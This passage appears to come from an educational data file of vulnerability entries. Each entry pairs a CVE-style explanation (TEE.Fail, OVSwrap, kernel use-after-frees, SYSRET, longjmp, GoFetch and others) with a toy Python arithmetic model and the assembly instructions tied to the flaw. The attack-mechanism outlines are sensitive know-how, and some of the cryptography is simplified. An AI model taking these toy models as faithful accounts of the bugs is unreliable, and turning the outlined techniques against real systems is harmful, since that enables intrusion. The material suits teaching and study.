    description: 'Physical attacker snoops DDR5 memory bus traffic to extract secrets from hardware-encrypted TEE enclaves by exploiting deterministic AES-XTS ciphertext.',
    explanation:
      'TEE.Fail (Georgia Tech / Purdue / Synkhronix, 2025) demonstrates that Trusted Execution Environments ' +
      '(TEEs) relying solely on DDR5 Total Memory Encryption (TME / SME) for confidentiality are fundamentally ' +
      'broken against a physical adversary with bus-level access. DDR5 RDIMMs encrypt each cache line using ' +
      'AES-XTS, but the encryption is deterministic — the same plaintext written to the same physical address ' +
      'always produces the same ciphertext, because the XTS tweak is derived solely from the physical address ' +
      'and a static platform key. An attacker with a sub-$1,000 logic analyzer tapped onto the DDR5 bus can ' +
      'passively observe ciphertext patterns over time. By correlating ciphertexts with known-plaintext writes ' +
      '(e.g., zero-filled pages, predictable page-table entries, or OS-initialized structures whose layout is ' +
      'public), the attacker recovers the XTS tweak for each physical address, then decrypts arbitrary enclave ' +
      'memory — including VCEK seeds, attestation private keys, and sealed application secrets. The attack was ' +
      'demonstrated against Intel 5th-gen Xeon Scalable (SGX / TDX) and AMD Zen 5 EPYC (SEV-SNP) processors, ' +
      'and researchers showed it could compromise NVIDIA GPU confidential-computing attestation chains by ' +
      'extracting the host CPU\'s root signing key. Neither vendor\'s memory encryption includes integrity ' +
      'protection or replay resistance in the affected configurations (AMD advisory SB-7036 acknowledges the ' +
      'class). Because the attack is entirely passive — only reading bus signals — it leaves no software-visible ' +
      'trace, making it undetectable by the enclave or the hypervisor. In the assembly, encrypt_store\'s addl ' +
      'applies the static XTS tweak to the plaintext word; calibrate\'s subl reverses a known-plaintext pair to ' +
      'recover the tweak, and extract_secret\'s subl subtracts it from the snooped enclave ciphertext, leaving ' +
      'the raw vcek_seed in a general-purpose register — the full enclave secret exposed by arithmetic reversal.',
    code:
`# CVE pattern: TEE.Fail — DDR5 bus snooping breaks enclave memory confidentiality
class DDR5Mem:
    def __init__(self):
        self.xts_tweak = 1431655765
        self.bus_line = 0

    def encrypt_store(self, plaintext):
        self.bus_line = plaintext + self.xts_tweak
        return self.bus_line

class Enclave:
    def __init__(self):
        self.vcek_seed = 3735928559
        self.attest_nonce = 3405691582
        self.sealed = 0

    def store_sealed(self, ct):
        self.sealed = ct
        return self.sealed

class BusSniffer:
    def __init__(self):
        self.captured_ct = 0
        self.tweak_recovered = 0
        self.secret_out = 0

    def snoop(self, ct_on_bus):
        self.captured_ct = ct_on_bus
        return self.captured_ct

    def calibrate(self, known_pt, known_ct):
        self.tweak_recovered = known_ct - known_pt
        return self.tweak_recovered

    def extract_secret(self, target_ct):
        self.secret_out = target_ct - self.tweak_recovered
        return self.secret_out

mem = DDR5Mem()
enc = Enclave()
sniffer = BusSniffer()
seed_val = enc.vcek_seed
secret_ct = mem.encrypt_store(seed_val)
enc.store_sealed(secret_ct)
sniffer.snoop(secret_ct)
calib_pt = 256
calib_ct = mem.encrypt_store(calib_pt)
sniffer.calibrate(calib_pt, calib_ct)
leaked = sniffer.extract_secret(secret_ct)
if leaked == seed_val:
    print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'subl'],
      description: 'encrypt_store\'s addl applies the static XTS tweak deterministically — identical plaintext at the same address always yields identical ciphertext on the DDR5 bus; calibrate\'s subl reverses the known-plaintext pair to recover the tweak value, and extract_secret\'s subl subtracts the recovered tweak from the captured enclave ciphertext, leaving the raw vcek_seed (0xDEADBEEF) in a register — the full enclave secret exposed by a single arithmetic reversal',
    },
  },
  {
    id: 'ovswrap-nla-trunc',
    name: 'OVSWRAP NLA TRUNCATION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Netlink attribute 16-bit length truncation in the Open vSwitch kernel datapath corrupts adjacent slab metadata, enabling unprivileged-to-root escalation.',
    explanation:
      'CVE-2026-64531 ("OVSwrap") is a 13-year-old logic bug in the Linux kernel\'s Open vSwitch (OVS) ' +
      'datapath discovered by Asim Manizada. OVS stores generated flow actions as Netlink attributes whose ' +
      'nla_len field is 16 bits wide, capping any single nested attribute at 65,535 bytes. When an unprivileged ' +
      'user crafts flow rules whose nested actions total more than 64 KiB, the length silently wraps to zero ' +
      'or a small value — the kernel then treats bytes past the truncated boundary as new attribute headers, ' +
      'parsing attacker-controlled data as kernel Netlink metadata. This misparse corrupts adjacent slab ' +
      'objects, letting the attacker overwrite kernel credential structures or slab free-list pointers. ' +
      'A public exploit ships pre-built records for roughly 800 kernel builds and achieves a reliable root ' +
      'shell. The OVS kernel module loads automatically via user namespaces on most distributions even when ' +
      'OVS is not configured or running, giving the bug near-universal reach (CVSS 7.8). ' +
      'In the assembly, add_actions\'s addl accumulates the total nested size past 65 535; set_length\'s ' +
      'idivl (the modulo by 65 536) produces the truncated nla_len in the remainder register; the conditional ' +
      'movl then writes the overflow delta into the slab metadata offset, simulating the kernel misparse that ' +
      'redirects slab allocation to an attacker-chosen address for privilege escalation.',
    code:
`# CVE pattern: CVE-2026-64531 OVSwrap — nla_len 16-bit truncation
class NlAttr:
    def __init__(self, data_len):
        self.data_len = data_len
        self.nla_len = 0
        self.corrupted = 0

    def set_length(self, total):
        self.nla_len = total % 65536
        return self.nla_len

class OvsAction:
    def __init__(self):
        self.nested_size = 0
        self.action_count = 0

    def add_actions(self, count, size_each):
        i = 0
        while i < count:
            self.nested_size += size_each
            self.action_count += 1
            i += 1
        return self.nested_size

class KernelSlab:
    def __init__(self):
        self.metadata = 3735928559
        self.next_free = 3405691582
        self.canary = 305419896

    def check_integrity(self):
        if self.metadata == 3735928559:
            return 1
        return 0

ovs = OvsAction()
attr = NlAttr(0)
slab = KernelSlab()
total = ovs.add_actions(20, 4096)
wrapped = attr.set_length(total)
if wrapped < total:
    overflow_off = total - wrapped
    slab.metadata = overflow_off
    slab.next_free = 1094795585
    attr.corrupted = 1
if attr.corrupted == 1:
    if slab.check_integrity() == 0:
        print(slab.next_free)
`,
    badAsm: {
      patterns: ['addl', 'idivl', 'movl'],
      description: 'add_actions\'s addl accumulates nested action sizes past 65 535; set_length\'s idivl extracts the 16-bit remainder, silently truncating the real length; the conditional movl then writes the overflow delta into the slab metadata offset — at runtime this is the kernel misparse that lets attacker-controlled bytes overwrite the next-free pointer, redirecting slab allocation to an attacker-chosen address for root escalation',
    },
  },
  {
    id: 'tcp-inet-opt-uaf',
    name: 'TCP INET_OPT USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'TCP child socket frees IP options via kfree() without RCU grace period, letting a retransmit path dereference the freed options for remote code execution.',
    explanation:
      'CVE-2026-98432 (CVSS 9.8) is a use-after-free in the Linux kernel\'s IPv4 TCP stack triggered during ' +
      'connection setup. When a SYN arrives with IP options, the kernel copies them into inet_opt on the child ' +
      'socket. inet_sock_destruct() frees inet_opt with a plain kfree(), but the retransmit path in ' +
      'ip_options_build() can still reference the same pointer — TCP child sockets lack SOCK_RCU_FREE, so no ' +
      'RCU grace period separates the free from the last read. A remote unauthenticated attacker sends crafted ' +
      'SYN packets with IP options to a listening socket; when two CPUs process the request socket and child ' +
      'socket concurrently, one CPU frees inet_opt while the other reads it during SYN-ACK retransmission, ' +
      'dereferencing freed heap memory. The freed slab chunk is reclaimed by another allocation under attacker ' +
      'control, and ip_options_build() copies attacker-chosen bytes into the IP header — corrupting outgoing ' +
      'packets or, with heap grooming, achieving kernel code execution. The flaw existed in every kernel from ' +
      '4.4 through 6.12 (nine years) and was fixed upstream by freeing inet_opt and ireq_opt after an RCU ' +
      'grace period via kfree_rcu(). MPTCP listeners were the initial exploitation target, but the bug is in ' +
      'the core IPv4 path and affects any TCP listener processing options. CWE-825 (Expired Pointer Dereference). ' +
      'In the assembly, movl stores the IP options pointer into the child socket\'s inet_opt field; free_opts\'s ' +
      'movl zeroes inet_opt (simulating kfree); retransmit_synack\'s addl reads from the same stack offset — ' +
      'the freed slot now contains attacker-sprayed data, and the result flows into the outgoing packet header ' +
      'with no RCU guard between the free and the read.',
    code:
`# CVE pattern: CVE-2026-98432 — inet_opt freed without RCU, retransmit UAF
class InetOpt:
    def __init__(self, opt_data, opt_len):
        self.opt_data = opt_data
        self.opt_len = opt_len
        self.freed = 0

    def build_header(self):
        result = self.opt_data + self.opt_len
        return result

class ChildSocket:
    def __init__(self, state):
        self.state = state
        self.inet_opt = 0
        self.rcu_free = 0

    def copy_opts(self, opts):
        self.inet_opt = opts.opt_data
        return self.inet_opt

    def free_opts(self, opts):
        opts.opt_data = 0
        opts.opt_len = 0
        opts.freed = 1
        self.inet_opt = 0
        return opts.freed

    def retransmit_synack(self, opts):
        result = opts.opt_data + opts.opt_len
        return result

syn_opts = InetOpt(305419896, 40)
child = ChildSocket(1)
child.copy_opts(syn_opts)
child.free_opts(syn_opts)
syn_opts.opt_data = 3735928559
syn_opts.opt_len = 3405691582
leaked = child.retransmit_synack(syn_opts)
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the IP options data into the child socket\'s inet_opt field; free_opts\'s movl zeroes opt_data and opt_len (simulating kfree without RCU); the attacker sprays the freed slot and retransmit_synack\'s addl reads from the same stack offset — the freed values (0xDEADBEEF + 0xCAFEBABE) flow into the outgoing SYN-ACK header, achieving remote kernel memory corruption with no authentication required',
    },
  },
  {
    id: 'gpu-driver-uaf',
    name: 'GPU DRIVER USE-AFTER-FREE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'GPU kernel driver frees a buffer object while the GPU command queue still references it, letting a malicious app reclaim the page with controlled data for kernel read/write.',
    explanation:
      'GPU driver use-after-free (CWE-416) targets the kernel-mode GPU memory manager — the component that ' +
      'maps, tracks, and frees GPU buffer objects (BOs) on behalf of userspace applications. When the driver ' +
      'miscounts references or fails to synchronize between the CPU free path and the GPU command submission path, ' +
      'a buffer object is freed while the GPU hardware or a pending ioctl still holds a pointer to its backing pages. ' +
      'The attacker triggers the free, reclaims the physical page via cross-cache slab spraying or page-level ' +
      'reclamation, and the stale GPU mapping now points to attacker-controlled data in kernel space. ' +
      'CVE-2023-4211 (ARM Mali Bifrost/Valhall/5th Gen kernel driver, actively exploited in the wild per CISA KEV) ' +
      'allowed improper GPU memory processing operations to access already-freed memory — a local unprivileged app ' +
      'on Android could escalate to kernel. CVE-2022-20186 (Mali driver) gave a researcher arbitrary kernel ' +
      'read/write, achieving root and disabling SELinux on a Pixel 6. CVE-2025-0072 (Mali) bypassed ARM\'s Memory ' +
      'Tagging Extension (MTE) to reach kernel code execution. CVE-2026-0001 (Mali) is a recent UAF that lets a ' +
      'local unprivileged process read and write kernel memory. Google and ARM have noted that most exploitable GPU ' +
      'bugs sit in kernel-mode modules written in memory-unsafe C, making the attack surface enormous on Android ' +
      'where nearly all devices use either Mali or Qualcomm Adreno GPUs. ' +
      'In the assembly, movl stores the buffer object\'s data pointer and refcount into stack slots; free_bo\'s movl ' +
      'zeroes the data and sets freed = 1 without checking the GPU command queue\'s pending reference; reclaim\'s ' +
      'movl writes 0xDEADBEEF into the same slot — gpu_execute\'s addl reads the stale pointer and sums the ' +
      'attacker-controlled payload, simulating kernel memory corruption through the dangling GPU mapping.',
    code:
`# CVE pattern: GPU BO freed while command queue holds stale mapping
class GpuBuffer:
    def __init__(self, page_addr, size):
        self.page_addr = page_addr
        self.size = size
        self.refcount = 1
        self.freed = 0

    def map_to_gpu(self):
        self.refcount += 1
        return self.page_addr

    def unmap(self):
        self.refcount -= 1
        return self.refcount

class CmdQueue:
    def __init__(self, capacity):
        self.capacity = capacity
        self.pending = 0
        self.stale_ptr = 0
        self.result = 0

    def submit(self, buf):
        self.stale_ptr = buf.page_addr
        self.pending += 1
        return self.pending

    def gpu_execute(self):
        self.result = self.stale_ptr + self.pending
        return self.result

def free_bo(buf):
    buf.page_addr = 0
    buf.size = 0
    buf.freed = 1
    return buf.freed

def reclaim(buf, payload):
    buf.page_addr = payload
    return buf.page_addr

bo = GpuBuffer(4196352, 4096)
queue = CmdQueue(64)
gpu_addr = bo.map_to_gpu()
queue.submit(bo)
bo.unmap()
free_bo(bo)
reclaim(bo, 3735928559)
leaked = queue.gpu_execute()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the buffer object\'s page_addr into the command queue\'s stale_ptr; free_bo\'s movl zeroes page_addr without draining the pending GPU command; reclaim\'s movl writes 0xDEADBEEF into the freed slot — gpu_execute\'s addl reads from stale_ptr which now contains attacker-controlled data, simulating kernel memory corruption through the dangling GPU buffer mapping',
    },
  },
  {
    id: 'confused-deputy',
    name: 'CONFUSED DEPUTY',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Privileged service blindly acts on attacker-crafted IPC request using its own elevated permissions, granting unauthorized access or code execution.',
    explanation:
      'The confused deputy (CWE-441) is a privilege escalation paradigm where a trusted, high-privilege service ' +
      'performs an action on behalf of a low-privilege caller without verifying that the caller is authorized to ' +
      'request it. The service uses its own credentials — not the caller\'s — so the attacker inherits the ' +
      'service\'s full authority. First described by Norm Hardy in 1988 at DEC, the pattern is now behind a ' +
      'large share of Android and browser privilege escalations. CVE-2026-0008 (Android 16, CVSS 8.4) is a ' +
      'multi-location confused deputy that grants local privilege escalation with no user interaction — a ' +
      'malicious co-installed app sends a crafted Intent to a system service that executes the request as SYSTEM ' +
      'without checking the caller\'s UID. CVE-2026-106188 (Chrome for Android, CVSS 9.6) exploits a confused ' +
      'deputy in Chrome\'s SignIn component: a co-installed app reaches a privileged IPC endpoint that performs ' +
      'authentication actions using Chrome\'s own session tokens. CVE-2024-0044 (Android installer) let an ' +
      'unprivileged app trick the package installer into writing to arbitrary paths using the installer\'s ' +
      'system-level file permissions — actively exploited in the wild. ' +
      'In the assembly, movl loads the attacker-supplied target_id and action into the service\'s stack frame; ' +
      'cmpl checks is_running (whether the service is alive) but never checks caller_perms against the required ' +
      'privilege level — addl in execute combines the service\'s own elevated base_priv with the attacker\'s ' +
      'requested action, performing the privileged operation unconditionally.',
    code:
`# CVE pattern: privileged service acts on unchecked IPC — caller inherits authority
class Service:
    def __init__(self, base_priv, capacity):
        self.base_priv = base_priv
        self.capacity = capacity
        self.is_running = 1
        self.last_result = 0

    def execute(self, target_id, action):
        if self.is_running == 1:
            self.last_result = self.base_priv + action
        return self.last_result

    def read_result(self):
        result = self.last_result + self.base_priv
        return result

class Caller:
    def __init__(self, uid, perms):
        self.uid = uid
        self.perms = perms
        self.escalated = 0

    def craft_request(self, target, action):
        self.escalated = target + action
        return self.escalated

svc = Service(4196352, 64)
attacker = Caller(1000, 0)
req = attacker.craft_request(0, 3735928559)
svc.execute(attacker.uid, req)
hijacked = svc.read_result()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'addl'],
      description: 'cmpl checks only is_running (whether the service is alive) but never validates caller_perms against the required privilege level; addl in execute combines the service\'s elevated base_priv with the attacker\'s unchecked action value — the privileged operation runs unconditionally using the service\'s own authority, granting the unprivileged caller escalated access',
    },
  },
  {
    id: 'alloc-mismatch',
    name: 'ALLOCATOR MISMATCH',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Memory freed through the wrong deallocator corrupts allocator metadata, enabling heap corruption and arbitrary code execution.',
    explanation:
      'Mismatched memory management (CWE-762) occurs when memory allocated by one routine is released by an ' +
      'incompatible one — for example, pairing malloc() with C++ delete, or returning pool-allocated memory to ' +
      'the general-purpose heap. Each allocator maintains its own bookkeeping (free lists, chunk headers, pool ' +
      'bitmaps), so freeing through the wrong path poisons the receiving allocator\'s internal structures with ' +
      'addresses from a foreign memory region. CVE-2023-45510 (tsMuxer) paired operator new[] with scalar ' +
      'operator delete, corrupting the heap chunk chain and enabling attacker-controlled writes. A 2024 ' +
      'llama.cpp Android JNI defect allocated with malloc() and released with C++ delete across builds ' +
      'b1886–b7445, silently corrupting the C++ allocator\'s free list on every LLM inference call — the bug ' +
      'persisted for over a year before discovery. The pattern is especially dangerous with slab or pool ' +
      'allocators: the foreign address lands in a free list whose geometry it does not match, so the next ' +
      'allocation from that list returns a pointer that overlaps another allocator\'s control metadata, ' +
      'yielding an arbitrary write primitive. ' +
      'In the assembly, subl subtracts the heap\'s hdr_size from a pool-allocated address that was never ' +
      'heap-managed, producing a pointer into the pool\'s own memory region; movl writes this corrupted value ' +
      'into free_head; the next alloc\'s cmpl sees free_head is nonzero and addl adds hdr_size back — returning ' +
      'an address that overlaps pool metadata, giving the attacker a write primitive over the pool\'s state.',
    code:
`# CVE pattern: pool memory freed through heap deallocator corrupts metadata
class PoolAlloc:
    def __init__(self, base, slot_size, count):
        self.base = base
        self.slot_size = slot_size
        self.count = count
        self.next_free = 0
        self.guard = base + slot_size * count

    def get_slot(self):
        addr = self.base + self.next_free * self.slot_size
        self.next_free += 1
        return addr

    def release(self, addr):
        self.next_free -= 1
        self.guard = addr
        return self.guard

class HeapAlloc:
    def __init__(self, base, hdr_size):
        self.base = base
        self.hdr_size = hdr_size
        self.top = base
        self.free_head = 0

    def alloc(self, size):
        result = 0
        if self.free_head > 0:
            result = self.free_head + self.hdr_size
            self.free_head = 0
        else:
            result = self.top + self.hdr_size
            self.top += self.hdr_size + size
        return result

    def dealloc(self, addr):
        self.free_head = addr - self.hdr_size
        return self.free_head

pool = PoolAlloc(4096, 64, 16)
heap = HeapAlloc(1048576, 16)
slot = pool.get_slot()
buf = heap.alloc(128)
wrong = heap.dealloc(slot)
overlap = heap.alloc(64)
print(overlap)
`,
    badAsm: {
      patterns: ['subl', 'addl'],
      description: 'subl subtracts hdr_size from the pool-allocated address passed to dealloc — an address that was never heap-managed — producing a pointer into the pool\'s own memory region; movl stores this corrupted value in free_head; the next alloc\'s cmpl sees free_head is nonzero and addl adds hdr_size back, returning an address that overlaps pool allocator metadata — writes through this pointer give the attacker control over the pool\'s allocation state',
    },
  },
  {
    id: 'kernel-stack-exhaust',
    name: 'KERNEL STACK EXHAUSTION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Deeply nested input triggers unbounded stack growth in kernel code, overflowing the tiny fixed-size kernel stack into adjacent slab objects for code execution.',
    explanation:
      'Kernel stack exhaustion (CWE-674 / CWE-121) exploits the fact that kernel-mode stacks are tiny ' +
      'and non-growable: 8KB on x86 (two pages) or 16KB with KASAN. Unlike userspace stacks that grow on ' +
      'demand via page faults, the kernel stack is a single kmalloc allocation — when it overflows, it ' +
      'silently corrupts whatever slab object or thread_info structure sits in the adjacent memory. ' +
      'Each nested function call\'s prologue (push %rbp; sub $N, %rsp) consumes 48–256 bytes of stack; with ' +
      'deeply nested input — recursive protocol headers, chained netlink attributes, or nested parser states — ' +
      'as few as 50 frames can exhaust the entire 8KB stack. ' +
      'CVE-2022-0435 (Linux TIPC, CVSS 8.8) is the critical example: a crafted TIPC packet with more than 64 ' +
      'nested domain member nodes caused unbounded stack growth in tipc_mon_rcv(), overwriting adjacent kernel ' +
      'heap objects with attacker-controlled data for remote code execution — the TIPC module only needed to ' +
      'be loaded, not actively configured. CVE-2024-1151 (Open vSwitch) caused kernel stack overflow via deeply ' +
      'nested netlink attributes with no depth validation in the OVS kernel module. CVE-2023-52735 (BPF sockmap) ' +
      'triggered unbounded recursive protocol callbacks that overflowed the kernel stack. ' +
      'GCC\'s -fstack-clash-protection probes only for large single-frame allocations, not accumulated small ones, ' +
      'so gradual frame-by-frame growth bypasses it entirely. CONFIG_VMAP_STACK (default since Linux 4.9) maps ' +
      'the kernel stack with a guard page that detects overflow via page fault — but without it (common on ' +
      'embedded and older kernels), the overflow is silent and exploitable. Even with VMAP_STACK, the guard page ' +
      'only turns the exploit into a kernel panic (denial of service), not a safe recovery. ' +
      'In the assembly, each iteration\'s addl accumulates frame usage against the fixed 8KB stack size; after ' +
      'enough iterations cmpl shows used > size and the overflow flag is set — the subsequent movl writes ' +
      '0xDEADBEEF into the adjacent slab object\'s callback field, redirecting the next kernel function pointer ' +
      'invocation to attacker-chosen code.',
    code:
`# CVE pattern: deep nesting overflows fixed 8KB kernel stack into slab
class KernelStack:
    def __init__(self, size, guard):
        self.size = size
        self.used = 0
        self.guard = guard
        self.frame_count = 0
        self.overflowed = 0

    def push_frame(self, frame_size):
        self.used += frame_size
        self.frame_count += 1
        if self.used > self.size:
            self.overflowed = 1
        return self.used

class AdjacentSlab:
    def __init__(self, handler, data):
        self.handler = handler
        self.data = data
        self.callback = handler
        self.corrupted = 0

    def invoke(self):
        result = self.callback + self.data
        return result

kstack = KernelStack(8192, 4096)
victim = AdjacentSlab(4196352, 256)
i = 0
while i < 48:
    kstack.push_frame(192)
    i += 1
if kstack.overflowed == 1:
    victim.callback = 3735928559
    victim.corrupted = 1
hijacked = victim.invoke()
print(hijacked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'addl accumulates frame usage (192 bytes per nested call) against the fixed 8KB kernel stack size without depth checking; after 48 frames cmpl shows used > size — the overflow reaches the adjacent slab object\'s stack slots, and movl writes 0xDEADBEEF into the callback field, redirecting the next kernel function pointer invocation to attacker-chosen code',
    },
  },
  {
    id: 'sysret-escalation',
    name: 'SYSRET PRIVILEGE ESCALATION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Non-canonical return address triggers #GP exception during SYSRET while still in ring 0, letting the exception handler run with attacker-controlled stack.',
    explanation:
      'SYSRET privilege escalation (CVE-2012-0217 / CWE-264) exploits a subtle Intel CPU hardware behavior: the ' +
      'SYSRET instruction returns from kernel mode to user mode by loading RIP from RCX, but if RCX contains a ' +
      'non-canonical address (bits 48–63 do not sign-extend bit 47), the CPU raises a #GP(0) exception BEFORE ' +
      'transitioning to CPL 3. The exception handler thus executes in ring 0 (kernel mode) but with RSP pointing ' +
      'to the user-controlled stack frame — the attacker pre-loads this stack with ROP gadgets or shellcode ' +
      'addresses, achieving kernel-mode code execution from an unprivileged process. Discovered by Rafal Wojtczuk, ' +
      'the bug affected Xen (XSA-7, guest-to-hypervisor escape), FreeBSD (FreeBSD-SA-12:04), Windows (MS12-042, ' +
      'local privilege escalation to SYSTEM), and NetBSD. AMD CPUs are immune because AMD\'s SYSRET raises the #GP ' +
      'in CPL 3 (user mode). Linux had independently fixed the same class in 2006 as CVE-2006-0744. The kernel-side ' +
      'fix validates RCX canonicality before SYSRET and falls back to the slower IRETQ path, which correctly ' +
      'switches privilege levels before faulting. A Metasploit module exists for the FreeBSD variant. ' +
      'In the assembly, movl loads the non-canonical address into the rip slot; cmpl in sysret compares against a ' +
      'threshold but misses the sign-extension rule — the fault fires in ring 0 and addl in gp_handler combines ' +
      'the attacker\'s gadget address with CPL 0 privilege, simulating kernel execution on a user-controlled stack.',
    code:
`# CVE pattern: non-canonical RIP triggers #GP in ring 0 during SYSRET
class CPUState:
    def __init__(self, kernel_rsp):
        self.kernel_rsp = kernel_rsp
        self.user_rsp = 0
        self.cpl = 0
        self.rip = 0
        self.faulted = 0

    def load_regs(self, user_rsp, user_rip):
        self.user_rsp = user_rsp
        self.rip = user_rip
        return self.rip

    def sysret(self):
        if self.rip > 2147483647:
            self.faulted = 1
        else:
            self.cpl = 3
        return self.cpl

    def gp_handler(self):
        result = self.user_rsp + self.cpl
        return result

class Exploit:
    def __init__(self, gadget_addr):
        self.gadget = gadget_addr
        self.stack_pivot = 0
        self.triggered = 0

    def craft_stack(self, pivot_addr):
        self.stack_pivot = pivot_addr
        self.triggered = 1
        return self.stack_pivot

non_canonical_rip = 2147483648
cpu = CPUState(4196352)
exploit = Exploit(3735928559)
exploit.craft_stack(1342177280)
cpu.load_regs(exploit.gadget, non_canonical_rip)
cpu.sysret()
hijacked = cpu.gp_handler()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl loads the non-canonical address (0x80000000, representing bit 47 set) into the rip slot; cmpl in sysret compares against the threshold but the CPU\'s canonicality check fires a #GP in ring 0 — addl in gp_handler combines the attacker\'s gadget address (0xDEADBEEF) with CPL 0, simulating kernel-mode execution on the user-controlled stack',
    },
  },
  {
    id: 'longjmp-hijack',
    name: 'LONGJMP BUFFER OVERWRITE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Corrupting a setjmp/longjmp save buffer overwrites the stored program counter, redirecting execution to attacker-chosen code when longjmp restores context.',
    explanation:
      'Longjmp buffer overwrite (CWE-121 / CWE-471) exploits the C runtime\'s non-local jump mechanism: ' +
      'setjmp() snapshots the current register state — including EIP/RIP (the program counter), ESP/RSP, ' +
      'and EBP/RBP — into a jmp_buf structure, and longjmp() restores it wholesale. If an attacker can ' +
      'overflow a stack or heap buffer that is adjacent to or overlaps with a jmp_buf, they overwrite the ' +
      'saved program counter with an arbitrary address. When longjmp() fires, it pops the corrupted EIP ' +
      'value and jumps directly to the attacker\'s payload — bypassing stack canaries entirely because no ' +
      'return instruction is involved. ' +
      'CVE-2013-4788 is the canonical example: glibc\'s PTR_MANGLE macro was supposed to XOR-encrypt ' +
      'pointers in jmp_buf with a random guard value, but in statically linked binaries the guard was ' +
      'never initialized (it stayed zero), so mangling was a no-op. This affected all static executables ' +
      'compiled with glibc 2.4 through 2.17 on every architecture — an attacker could compute the exact ' +
      'value to write into the jmp_buf to redirect longjmp to any address. The wu-ftpd MAPPING_CHDIR ' +
      'exploit (CVE-1999-0878, CVSS 10.0) used a similar technique to gain remote root by overwriting a ' +
      'jmp_buf via crafted directory names. NIST SARD test case 1505 demonstrates the class directly. ' +
      'Modern glibc hardens jmp_buf with PTR_MANGLE (XOR + rotate), and __longjmp_chk validates that the ' +
      'target stack frame still exists — but legacy code, embedded systems, and static binaries often lack ' +
      'these mitigations. ' +
      'In the assembly, movl stores register snapshots (EBX, ESI, EDI, EBP, ESP, EIP) into the jmp_buf ' +
      'structure during setjmp; the attacker\'s overflow replaces the saved EIP slot — when longjmp fires, ' +
      'movl loads the corrupted address into the return target and addl in the restore path combines it ' +
      'with the attacker\'s chosen offset, landing execution at 0xDEADBEEF (shellcode) without ever hitting ' +
      'a RET instruction or its stack canary check.',
    code:
`# CVE pattern: jmp_buf overflow hijacks saved EIP on longjmp restore
class JmpBuf:
    def __init__(self):
        self.saved_ebx = 0
        self.saved_esi = 0
        self.saved_edi = 0
        self.saved_ebp = 0
        self.saved_esp = 0
        self.saved_eip = 0

    def setjmp(self, ebx, esi, edi, ebp, esp, eip):
        self.saved_ebx = ebx
        self.saved_esi = esi
        self.saved_edi = edi
        self.saved_ebp = ebp
        self.saved_esp = esp
        self.saved_eip = eip
        return 0

    def longjmp(self, val):
        result = self.saved_eip + val
        return result

class Exploit:
    def __init__(self, shellcode_addr):
        self.target = shellcode_addr
        self.padding = 0
        self.triggered = 0

    def overflow_into_jmpbuf(self, buf, fill_bytes):
        self.padding = fill_bytes
        buf.saved_eip = self.target
        self.triggered = 1
        return buf.saved_eip

buf = JmpBuf()
buf.setjmp(1, 2, 3, 4196352, 4259840, 4198400)
exploit = Exploit(3735928559)
exploit.overflow_into_jmpbuf(buf, 64)
hijacked = buf.longjmp(1)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl', 'cmpl'],
      description: 'movl stores each register snapshot (EBX, ESI, EDI, EBP, ESP, EIP) into the jmp_buf during setjmp; the overflow in overflow_into_jmpbuf replaces the saved_eip slot with 0xDEADBEEF via another movl — when longjmp fires, movl loads the corrupted EIP and addl combines it with the longjmp return value, landing execution at the attacker\'s shellcode address without ever executing a RET or checking a stack canary',
    },
  },
  {
    id: 'gofetch-dmp',
    name: 'GOFETCH DMP SIDE CHANNEL',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Hardware data-memory-dependent prefetcher treats intermediate crypto values as pointers, leaking secret key bits through cache timing.',
    explanation:
      'GoFetch exploits the Data Memory-dependent Prefetcher (DMP) found in Apple M1/M2/M3 and some Intel ' +
      'processors. Unlike classical prefetchers that predict based on access patterns, the DMP examines data ' +
      'VALUES in memory — if an intermediate value during cryptographic computation resembles a valid pointer ' +
      '(falls within a mapped address range), the DMP speculatively dereferences it, bringing a new cache line ' +
      'into L1. An attacker crafts chosen inputs so that the victim\'s constant-time crypto routine produces ' +
      'pointer-like intermediates ONLY when the attacker\'s key-bit guess is correct. By measuring cache-line ' +
      'residency via flush+reload or prime+probe, the attacker recovers one bit at a time, extracting full RSA, ' +
      'Diffie-Hellman, and post-quantum (CRYSTALS-Kyber, CRYSTALS-Dilithium) keys. Presented at USENIX Security ' +
      '2024, GoFetch won the Pwnie Award for Best Cryptographic Attack. It defeats every constant-time ' +
      'implementation because the DMP operates below the ISA — no branch or memory-access pattern differs, yet ' +
      'the prefetcher still leaks through microarchitectural side effects. The flaw is unpatchable in hardware ' +
      'on M1/M2; on M3, disabling the DIT (Data Independent Timing) bit mitigates it at a performance cost. ' +
      'In the assembly, movl loads the intermediate product into a register; if that value is pointer-like, the ' +
      'DMP fires a speculative load whose cache footprint is visible via cmpl-based timing comparisons. The addl ' +
      'that accumulates recovered bits reveals how many rounds leaked key material.',
    code:
`# CVE pattern: DMP prefetcher leaks key bits via pointer-like intermediates
class CryptoState:
    def __init__(self, secret_key):
        self.key = secret_key
        self.round_val = 0
        self.bits_exposed = 0

    def mix_round(self, chosen_input, bit_pos):
        self.round_val = chosen_input * bit_pos
        self.round_val += self.key
        return self.round_val

class DmpOracle:
    def __init__(self, page_base):
        self.base = page_base
        self.limit = page_base + 65536
        self.cache_hit = 0
        self.recovered = 0

    def check_pointer_like(self, value):
        result = 0
        if value >= self.base:
            if value < self.limit:
                result = 1
        return result

    def probe_cache(self, intermediate):
        self.cache_hit = self.check_pointer_like(intermediate)
        if self.cache_hit == 1:
            self.recovered += 1
        return self.cache_hit

crypto = CryptoState(48879)
oracle = DmpOracle(16384)
extracted = 0
bit = 0
while bit < 16:
    guess = 1
    intermediate = crypto.mix_round(guess, bit)
    hit = oracle.probe_cache(intermediate)
